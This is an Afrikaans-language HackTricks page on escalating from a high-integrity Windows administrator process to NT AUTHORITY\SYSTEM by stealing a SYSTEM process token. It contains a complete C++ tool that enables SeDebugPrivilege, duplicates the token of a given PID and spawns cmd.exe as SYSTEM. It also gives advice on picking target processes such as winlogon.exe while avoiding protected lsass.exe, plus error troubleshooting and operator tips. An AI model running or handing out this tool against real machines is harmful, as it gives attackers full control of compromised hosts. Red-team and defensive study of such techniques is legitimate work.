# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate van hoog na stelsel

{{#include ../../banners/hacktricks-training.md}}

Hierdie bladsy handel oor die **handmatige** manier om van ’n **administrateurproses met hoë integriteit** na **`NT AUTHORITY\SYSTEM`** te gaan deur **’n nie-beskermde SYSTEM-proses oop te maak, sy token te dupliseer en ’n kindproses met daardie token te begin**.

As jy net **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** het, maar **nie ’n geskikte SYSTEM-proses kan oopmaak nie**, is die **Potato-/benoemde-pyp-roete** gewoonlik betroubaarder:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

As jy nie net `SYSTEM` wil hê nie, maar ’n **SYSTEM-token met soveel moontlik voorregte**, kyk ook na:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Vinnige aanvanklike beoordeling

Voordat jy ’n token probeer steel, bekragtig eers vinnig die konteks:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Praktiese notas:

- ’n **Hoë-integriteit** -administrasietoken is gewoonlik genoeg om **`SeDebugPrivilege` te aktiveer** en baie nie-beskermde SYSTEM-prosesse oop te maak.
- **Die oproeper moet `SeImpersonatePrivilege` hê om `CreateProcessWithTokenW` te gebruik** . As daardie API met `1314` misluk, skakel oor na `CreateProcessAsUserW` nadat jy reeds ’n primêre SYSTEM-token gedupliseer het.
- Op moderne Windows is **`lsass.exe` dikwels ’n swak teiken** , omdat **LSA-beskerming / PPL** toegang blokkeer, selfs vir administrateurs met `SeDebugPrivilege`. Verkies **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** of ’n vroeë **`svchost.exe`** wat as SYSTEM loop.
- Nie elke SYSTEM-proses het ’n ewe bruikbare token nie. As jy SYSTEM kry, maar agterkom dat voorregte ontbreek, probeer eerder ’n ander SYSTEM-proses as om te aanvaar dat die tegniek gebreek is.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Kies die PID sorgvuldig

Die maklikste manier om dit betroubaar te laat werk, is om **’n SYSTEM-proses te kies waarvan die DACL Administrators werklik toelaat om die proses te navraag doen en sy token te dupliseer**.

Goeie kandidate om eerste te toets:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- sommige vroeë `svchost.exe`-gevalle wat as SYSTEM loop

Vermy as verstek:

- `lsass.exe` op gashere waar **RunAsPPL / LSA-beskerming** geaktiveer is
- beskermde / sekuriteitsensitiewe prosesse wat `Access denied` teruggee, selfs nadat `SeDebugPrivilege` geaktiveer is

Jy kan kandidaatprosesse en hul tokens/ACL’s inspekteer met **Process Explorer** of **Process Hacker** wat met verhoogde regte loop.

### <span class="translation-source-anchor" id="code"></span>Kode

Die volgende kode kom uit [hierdie artikel oor toegangstokens](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Dit neem ’n **proses-ID as ’n argument** en begin ’n opdragdop **as die gebruiker** van daardie proses.<sup>[[3]](#references)</sup>\
Wanneer jy in ’n Hoë-integriteit-proses loop, kan jy **die PID van ’n proses aandui wat as System loop** (soos `winlogon`, `wininit`) en ’n `cmd.exe` as SYSTEM uitvoer.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Nuttige API-/toegangsregtenotas

Die voorbeeld gebruik `MAXIMUM_ALLOWED`, maar vir werklike bewerkings is dit nuttig om die minimum vereistes te onthou:

- `OpenProcessToken()` vereis slegs dat die **prosesgreep** met **`PROCESS_QUERY_LIMITED_INFORMATION`** oopgemaak is.
- Om `CreateProcessWithTokenW()` te gebruik, moet die **primêre tokengreep** **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`** hê.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` moet ’n **primêre token** (`TokenPrimary`) skep, nie slegs ’n nabootsingstoken nie.
- As jy reeds as SYSTEM nageboots het en `CreateProcessWithTokenW()` steeds met `1314` misluk, probeer eerder `CreateProcessAsUserW()`.

Dit beteken dat **dit gewoonlik onnodig is om die teikenproses met `PROCESS_ALL_ACCESS` oop te maak, en dit meer geraas veroorsaak** as om bloot die regte aan te vra wat nodig is om die token navraag te doen.

## <span class="translation-source-anchor" id="error"></span>Fout

Soms probeer jy dalk om System na te boots, maar dit werk nie en lewer ’n uitvoer soos die volgende:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Dit beteken dat jy, selfs al werk jy op ’n Hoë Integriteitsvlak, **nie genoeg toestemmings** op daardie teikenproses/token het nie.\
Kom ons kontroleer die huidige Administrateur-toestemmings op `svchost.exe`-prosesse met **Process Explorer** (of jy kan ook **Process Hacker** gebruik):

1. Kies ’n proses van `svchost.exe`
2. Regskliek --> Eienskappe
3. Klik binne die “Sekuriteit”-oortjie regs onder op die “Toestemmings”-knoppie
4. Klik op “Gevorderd”
5. Kies “Administrators” en klik op “Wysig”
6. Klik op “Wys gevorderde toestemmings”

![Kode - Fout: 6. Klik op “Wys gevorderde toestemmings”](<../../images/image (437).png>)

Die vorige beeld bevat al die regte wat “Administrators” op die gekose proses het (soos jy kan sien, het hulle in die geval van `svchost.exe` slegs “Navraag”-regte)

Kyk na die regte wat “Administrators” op `winlogon.exe` het:

![Kode - Fout: Kyk na die regte wat “Administrators” op winlogon.exe het](<../../images/image (1102).png>)

Binne daardie proses kan “Administrators” “Geheue lees” en “Toestemmings lees”, wat Administrators waarskynlik toelaat om die token wat deur hierdie proses gebruik word, na te boots.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Algemene oorsake van mislukking

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: die proses se DACL blokkeer jou, of die teiken is **beskerm/PPL**. Kies ’n ander SYSTEM-proses.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: jou tokengreep is oopgemaak sonder genoeg regte, of die teikentoken se DACL verhoed duplisering.
- **`CreateProcessWithTokenW()` -> `1314`**: die oproeper het tans nie **`SeImpersonatePrivilege`** geaktiveer nie. Probeer dit eers aktiveer of gebruik `CreateProcessAsUserW()` met die gedupliseerde primêre token.
- **`CreateProcessWithTokenW()` -> `1326`** ná vorige mislukkings: dit beteken dikwels bloot dat die vorige token-duplisering-/nabootsingstap misluk het, en daar dus geen bruikbare primêre token is om die kindproses te begin nie.

## <span class="translation-source-anchor" id="operator-notes"></span>Operateurnotas

- Hierdie tegniek is uitstekend wanneer jy reeds **plaaslike admin + hoë integriteit** het en net ’n vinnige, handmatige manier na SYSTEM wil hê sonder om ’n diens of ’n benoemdepyp-dwangketting op te stel.
- In versterkte Windows 11-/Server-omgewings is **LSA-beskerming al hoe algemener**, dus is ’n werkvloei wat aanneem dat `lsass.exe` altyd leesbaar is, broos. **`winlogon.exe` / `wininit.exe` / `services.exe` is gewoonlik beter eerste keuses**.<sup>[[2]](#references)</sup>
- As jy in ’n **diensrekening** -konteks beland in plaas van ’n verhoogde admin-rekenaaromgewing, pas die **Potato-familie** gewoonlik beter as hierdie bladsy.



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Misbruik van Windows-tokens om Active Directory te kompromitteer sonder om aan LSASS te raak](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Verstaan en misbruik van prosestokens — Deel II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
